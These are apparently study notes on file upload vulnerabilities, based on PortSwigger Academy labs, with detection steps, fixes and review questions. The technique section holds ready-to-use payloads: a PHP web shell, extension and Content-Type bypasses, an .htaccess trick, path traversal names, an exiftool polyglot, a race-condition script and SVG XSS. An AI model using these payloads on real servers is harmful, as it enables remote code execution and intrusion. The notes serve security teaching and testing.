# File upload vulnerabilities

[Back to index](../README.md) | Source: PortSwigger Web Security Academy, *File upload vulnerabilities*

Placeholder: `TARGET` is the vulnerable site. The examples use PHP; adapt them to the target's technology.

## Description

The server accepts files without properly checking their name, type, content or size. The impact depends on two things: what is not validated, and what the server does with the file afterwards.

| What fails | Consequence |
| --- | --- |
| Type, and the folder runs scripts | Web shell and remote code execution |
| Name | Overwriting files, or writing to other folders with path traversal |
| Size | Filling the disk (denial of service) |
| Type, but nothing runs on the server | Stored XSS through HTML or SVG |
| Safe storage, unsafe processing | XXE through XML-based files such as DOCX, XLSX or SVG |

**How the server decides:** it maps the extension to a MIME type. If that type is executable and configured to run, it runs the file. If it is not configured, it may return an error or show the source as text. Different folders and servers behind a proxy may have different settings.

## How to detect it

1. Upload a normal file and **find its final URL**. In Burp, enable images in the HTTP history filter.
2. Upload a harmless script and request it:

```php
<?php echo 7*191; ?>
```

3. If you see `1337`, it runs. If you see the source, the type was accepted but that folder does not execute it.
4. If it is rejected, change **one thing at a time** to find out what is checked: extension, `Content-Type`, or content.
5. Look for differences between the name you send and the name in the response.
6. Send `OPTIONS` to several paths to see whether `PUT` is allowed.

| Observation | Meaning |
| --- | --- |
| Accepted after changing only `Content-Type` | It trusts the client's header |
| The response shows a modified name | It cleans the name: look for encodings that survive |
| A real image with a script extension is accepted | It checks content, not the extension |
| The file exists for an instant and then disappears | It validates after saving: race condition |

## How to fix or prevent it

1. Use an **allowlist of extensions**, not a blocklist.
2. **Rename the file** with a random name, and reject names with `../` or path separators.
3. Validate completely **before** moving the file to its final location.
4. Use the framework's upload handling instead of your own.
5. Store files outside the web root or on another domain, without execution permission.
6. Serve them with a fixed `Content-Type`, `X-Content-Type-Options: nosniff` and `Content-Disposition: attachment`.
7. Limit size, and block users from uploading configuration files.

Points 5 to 7 do not come from the Academy.

```php
$allowed = ['jpg' => 'image/jpeg', 'png' => 'image/png'];
$ext  = strtolower(pathinfo($_FILES['f']['name'], PATHINFO_EXTENSION));
$mime = (new finfo(FILEINFO_MIME_TYPE))->file($_FILES['f']['tmp_name']);

if (!isset($allowed[$ext]) || $allowed[$ext] !== $mime) { http_response_code(400); exit; }

$name = bin2hex(random_bytes(16)) . '.' . $ext;
move_uploaded_file($_FILES['f']['tmp_name'], '/srv/uploads/' . $name);  // outside the web root
```

## Techniques and payloads

### 1. Upload a script directly

**When:** there is no validation.

Read a file, or run commands:

```php
<?php echo file_get_contents('/etc/hostname'); ?>
<?php system($_GET['command']); ?>
```

```http
GET /uploads/exploit.php?command=id HTTP/1.1
Host: TARGET
```

Lab: Remote code execution via web shell upload (Apprentice)

### 2. Change the Content-Type

**When:** the error mentions the allowed MIME types.

Change only the header of the file's part:

```text
Content-Disposition: form-data; name="photo"; filename="exploit.php"
Content-Type: image/jpeg

<?php system($_GET['command']); ?>
```

Lab: Web shell upload via Content-Type restriction bypass (Apprentice)

### 3. Write to another folder

**When:** the script uploads, but is shown as text.

**Identify:** the response tells you the saved path. If `../` disappears, encode the slash.

```text
filename="../exploit.php"
filename="..%2fexploit.php"
```

Then request it from the parent folder. If uploads are stored in `/files/photos/`, the script is now at `/files/exploit.php`.

Lab: Web shell upload via path traversal (Practitioner)

### 4. Upload the server's configuration

**When:** script extensions are blocked, but the server is Apache and accepts `.htaccess`.

First file:

```text
filename=".htaccess"
Content-Type: text/plain

AddType application/x-httpd-php .l33t
```

Second file: your script as `exploit.l33t`. It requires `AllowOverride` to permit it, and PHP running as an Apache module: with PHP-FPM you need `SetHandler` instead. On IIS, the equivalent is `web.config`.

Lab: Web shell upload via extension blacklist bypass (Practitioner)

### 5. Disguise the extension

**When:** the validator and the server read the name differently.

```text
exploit.php%00.jpg       null byte (PHP before 5.3.4)
exploit.pHp              case
exploit.php.jpg          double extension
exploit.php.             trailing dot or space (Windows)
exploit%2Ephp            encoded dot
exploit.asp;.jpg         semicolon (IIS 6)
exploit.p.phphp          the filter removes ".php" once
exploit.php5  .shtml     less common extensions
```

**Identify:** the response shows the name already cut, for example `exploit.php`.

Lab: Web shell upload via obfuscated file extension (Practitioner)

### 6. Polyglot file

**When:** the content is checked (signature or dimensions), but the extension is not.

```bash
exiftool -Comment="<?php echo 'START '.file_get_contents('/etc/hostname').' END'; ?>" photo.jpg -o polyglot.php
```

The `START` and `END` markers help you find the output among the binary data.

Lab: Remote code execution via polyglot web shell upload (Practitioner)

### 7. Race against validation

**When:** the file is saved in its public location, then checked and deleted.

**Identify:** request the file many times while uploading it. Some `200` responses appear among the `404`.

```python
def queueRequests(target, wordlists):
    engine = RequestEngine(endpoint=target.endpoint, concurrentConnections=10)
    engine.queue(UPLOAD_REQUEST, gate='race1')
    for x in range(5):
        engine.queue(GET_FILE_REQUEST, gate='race1')
    engine.openGate('race1')
    engine.complete(timeout=60)

def handleResponse(req, interesting):
    table.add(req)
```

`UPLOAD_REQUEST` and `GET_FILE_REQUEST` are strings with the two complete raw requests.

In uploads by URL, a large file with the payload at the start and padding afterwards widens the window.

Lab: Web shell upload via race condition (Expert)

### 8. Without code execution

These appear in the theory, without a lab in this topic.

Stored XSS, only if the file is served from the same origin and opened directly. Scripts do not run when an SVG is loaded through `<img>`:

```xml
<svg xmlns="http://www.w3.org/2000/svg"><script>alert(document.domain)</script></svg>
```

Upload with `PUT`:

```http
PUT /images/exploit.php HTTP/1.1
Host: TARGET
Content-Type: application/x-httpd-php

<?php echo 7*191; ?>
```

## Beyond the Academy

Additions that do not come from the Academy.

### Extensions by technology

```text
PHP:      .php3 .php4 .php5 .php7 .phtml .phar .pht
ASP.NET:  .aspx .ashx .asmx .config
ASP:      .asp .asa .cer          (classic ASP, old IIS)
Java:     .jsp .jspx .jsw .war
Other:    .shtml .cgi .pl
```

### Multipart tricks

Validators and applications may read these differently:

```text
filename="a.jpg"; filename="a.php"
filename=a.php
filename*=UTF-8''a.php
filename="a.php\n.jpg"
```

### Attack the file processor

- **ImageMagick, Ghostscript and ExifTool** have had serious vulnerabilities. Find out the version.
- **ZIP archives:** entries with `../` (Zip Slip) and symbolic links.
- **CSV files:** formulas such as `=1+1` run when someone opens the export in Excel.
- **PDF and SVG** converted on the server: try SSRF.

### Images that are re-encoded

If the server resizes images, metadata is lost. Check which bytes survive the conversion before giving up; some payloads are designed to persist in PNG or GIF data.

### Access to other users' files

Check whether the upload URL is guessable or accessible without a session. It is often easier to find than code execution.

### On a real engagement

Upload something harmless that proves execution, use a random file name, and never leave a web shell accessible. Note the path, delete the file and mention it in the report.

## Review questions

Self-check questions on the causes, limits and defences of this topic. Click one to see its answer.

<details>
<summary>Why is it not enough to check the <code>Content-Type</code> and the first bytes of a file?</summary>

The client controls both. A polyglot can be a valid image and contain PHP code at the same time. What decides execution is the final name, the location and the configuration of the server in that folder.

</details>

<details>
<summary>A PHP file uploads correctly but is returned as text. What does that show?</summary>

The upload works, but that folder does not run PHP. The next checks are writing to another folder through the file name, other extensions, a configuration file such as `.htaccess`, and a local file inclusion that loads the uploaded file.

</details>

<details>
<summary>Why serve user files from a different domain?</summary>

An SVG or HTML file opened directly runs scripts with the origin of the domain that serves it. On a separate site, that script cannot use the application's session or read its data. `Content-Disposition: attachment` and `X-Content-Type-Options: nosniff` add protection, but do not replace the separation.

</details>

<details>
<summary>The name, extension and content are validated, and nothing is executed in the folder. What can still go wrong?</summary>

The software that processes the file: image libraries, document converters, antivirus and archive extraction. A ZIP entry named `../../path/file` can write outside the destination (Zip Slip), and a small archive can expand to a huge size. Processing needs isolation, limits and a check of each resolved path.

</details>
